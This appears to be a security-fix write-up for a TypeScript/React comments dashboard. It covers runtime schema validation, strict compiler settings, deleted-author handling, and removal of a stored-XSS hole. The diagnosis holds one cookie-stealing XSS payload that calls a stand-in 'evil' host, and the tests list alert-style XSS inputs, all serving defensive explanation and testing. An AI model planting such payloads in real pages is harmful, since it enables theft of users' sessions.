# Comments dashboard: hardening the data boundary and rendering

## Diagnosis

There are four defects, and they make each other worse:

1. **`as Comment[]` on `response.json()`**: the assertion does nothing at runtime. Whatever the server or an intermediary returns (an error object, `null`, a renamed field, or an attacker-controlled string) is *typed* as `Comment[]` and flows unchecked into rendering.
2. **`strict: false`**: `strictNullChecks` is off, so `author?: Author` is treated as always present. The compiler cannot see that `author` can be missing, and that is why `author!.name` looked harmless. `noImplicitAny` is off too, so `any` leaks silently.
3. **`author!.name`**: deleted users come back as `author: null` or without the field. The non-null assertion tells the compiler to stop checking, and the render crashes. Without an error boundary, one bad comment blanks the whole dashboard.
4. **`dangerouslySetInnerHTML` with comment bodies**: this is stored XSS. Any user who can post a comment can run script in every viewer's session, for example `<img src=x onerror=fetch('//evil/?c='+document.cookie)>`. "Bold formatting" is a tiny requirement bought with arbitrary HTML.

## Fix 1: parse the response at the boundary

Use a schema as the single source of truth for both the type and the validator. Zod is shown; Valibot or a hand-written guard would do the same job.

```ts
// contracts/comment.ts
import { z } from "zod";

const Author = z.object({
  id: z.string(),
  name: z.string().max(200),
  avatarUrl: z.string().url().optional(),
});

export const CommentSchema = z.object({
  id: z.string(),
  body: z.string().max(10_000),          // raw text with lightweight markup, never HTML
  createdAt: z.string().datetime(),
  author: Author.nullable().optional(),  // deleted users: null or absent
});
export type Comment = z.infer<typeof CommentSchema>;

export type Result<T> = { ok: true; value: T } | { ok: false; error: string };

export async function fetchComments(signal?: AbortSignal): Promise<Result<Comment[]>> {
  const res = await fetch("/api/comments", { signal, headers: { Accept: "application/json" } });
  if (!res.ok) return { ok: false, error: `HTTP ${res.status}` };
  const json: unknown = await res.json();
  const parsed = z.array(CommentSchema).safeParse(json);
  return parsed.success
    ? { ok: true, value: parsed.data }
    : { ok: false, error: parsed.error.issues.map(i => `${i.path.join(".")}: ${i.message}`).join("; ") };
}
```

Design choice: one malformed comment fails the whole list here. If you would rather show the valid comments, parse each element with `CommentSchema.safeParse`, keep the ones that pass, and report how many were dropped to telemetry. If the backend is also TypeScript, put this schema in a shared `contracts` package so both sides validate against the same rules.

## Fix 2: model the missing author in the type and handle it

```tsx
function AuthorLabel({ author }: { author: Comment["author"] }) {
  if (!author) return <span className="author deleted">Deleted user</span>;
  return <span className="author">{author.name}</span>;
}
```

With `strictNullChecks` on, `author.name` without the check is a compile error. Remove every `!` on data that came from the network. Add the lint rule `@typescript-eslint/no-non-null-assertion` so new ones are flagged.

## Fix 3: keep bold formatting without rendering HTML

The safest option is to stop treating the body as HTML. Treat it as text with a very small markup language, such as `**bold**` (Markdown-style), and render it to React elements. React escapes every string child, so nothing the user types can become markup:

```tsx
const BOLD = /\*\*(.+?)\*\*/g;

export function FormattedBody({ text }: { text: string }) {
  const parts: React.ReactNode[] = [];
  let last = 0;
  for (const m of text.matchAll(BOLD)) {
    const start = m.index ?? 0;
    if (start > last) parts.push(text.slice(last, start));
    parts.push(<strong key={start}>{m[1]}</strong>);
    last = start + m[0].length;
  }
  if (last < text.length) parts.push(text.slice(last));
  return <p className="comment-body">{parts}</p>;
}
```

If existing comments are **already stored as HTML** with `<b>`/`<strong>`, and migrating them is not possible yet, sanitize with an allowlist before injecting:

```tsx
import DOMPurify from "dompurify";

const clean = DOMPurify.sanitize(comment.body, {
  ALLOWED_TAGS: ["b", "strong", "em", "i", "br", "p"],
  ALLOWED_ATTR: [],                      // no href, style, on* handlers
});
return <p className="comment-body" dangerouslySetInnerHTML={{ __html: clean }} />;
```

Prefer the first approach. If you use the second, isolate the only `dangerouslySetInnerHTML` in one reviewed `SafeHtml` component and ban it elsewhere with `react/no-danger`. Sanitize on output even if the server also sanitizes on input, because stored data outlives validation rules. Also:

- Add a Content Security Policy (`script-src 'self'`, no `'unsafe-inline'`) as defense in depth, so a sanitizer bypass cannot run inline script.
- Server side: validate `body` length and encoding on write. Long term, migrate stored HTML to the markup format with a one-off script.

## Fix 4: turn on strict mode without a big-bang rewrite

```jsonc
{
  "compilerOptions": {
    "strict": true,
    "noUncheckedIndexedAccess": true,
    "useUnknownInCatchVariables": true,
    "noImplicitReturns": true
  }
}
```

If this produces hundreds of errors, enable the flags one at a time (`strictNullChecks` first, since it is the one that would have caught this crash). Fix the errors module by module, starting with the comments feature. Where a backlog is unavoidable, use `// @ts-expect-error <reason>` and never `any` or `@ts-ignore`. Run `tsc --noEmit` in CI, because the bundler strips types without checking them.

Add a component-level error boundary around the comments list so one unexpected render failure degrades that panel, not the whole dashboard.

## Verification

- **Parser unit tests** (Vitest): a valid list; `author: null`; `author` absent; `author` with a missing `name`; `body` as a number; a non-array top level; an `{ error: "..." }` payload; an oversized body. Assert `ok: false` with a useful message for each invalid case, and `ok: true` for deleted authors.
- **XSS regression tests** with React Testing Library. Render `FormattedBody` with payloads such as `<img src=x onerror=alert(1)>`, `<script>alert(1)</script>`, `**<svg onload=alert(1)>**`, and `javascript:` text. Assert `container.querySelector("img, script, svg")` is `null` and the text appears literally. If you use DOMPurify, assert `<b>x</b>` survives and `onerror`/`style` attributes are stripped.
- **Formatting test**: `"a **b** c"` renders exactly one `<strong>` containing `b`. Also test unbalanced `**` and adjacent bold segments.
- **Deleted-user test**: rendering a comment with `author: null` shows "Deleted user" and does not throw.
- **Type gate**: `tsc --noEmit` passes with `strict: true`. A grep or lint run shows no `as Comment`, no `!` on API data, and `dangerouslySetInnerHTML` only in `SafeHtml`, if that component is kept.
- **E2E** (Playwright): seed a malicious comment, load the dashboard, and assert no dialog event fires and the CSP report endpoint receives nothing.

## Trade-offs and uncertainty

- Moving to markup-to-React changes the stored format. Existing HTML comments need either the sanitizing path or a migration, and I do not know the current storage format.
- Runtime validation costs a few milliseconds for large lists. That is acceptable for a dashboard; paginate if lists are huge.
- DOMPurify depends on correct configuration and on staying up to date. Keep it patched and keep the allowlist minimal.
- Enabling `strict` across a large codebase may take a staged plan. The comments module can be made strict-clean first.
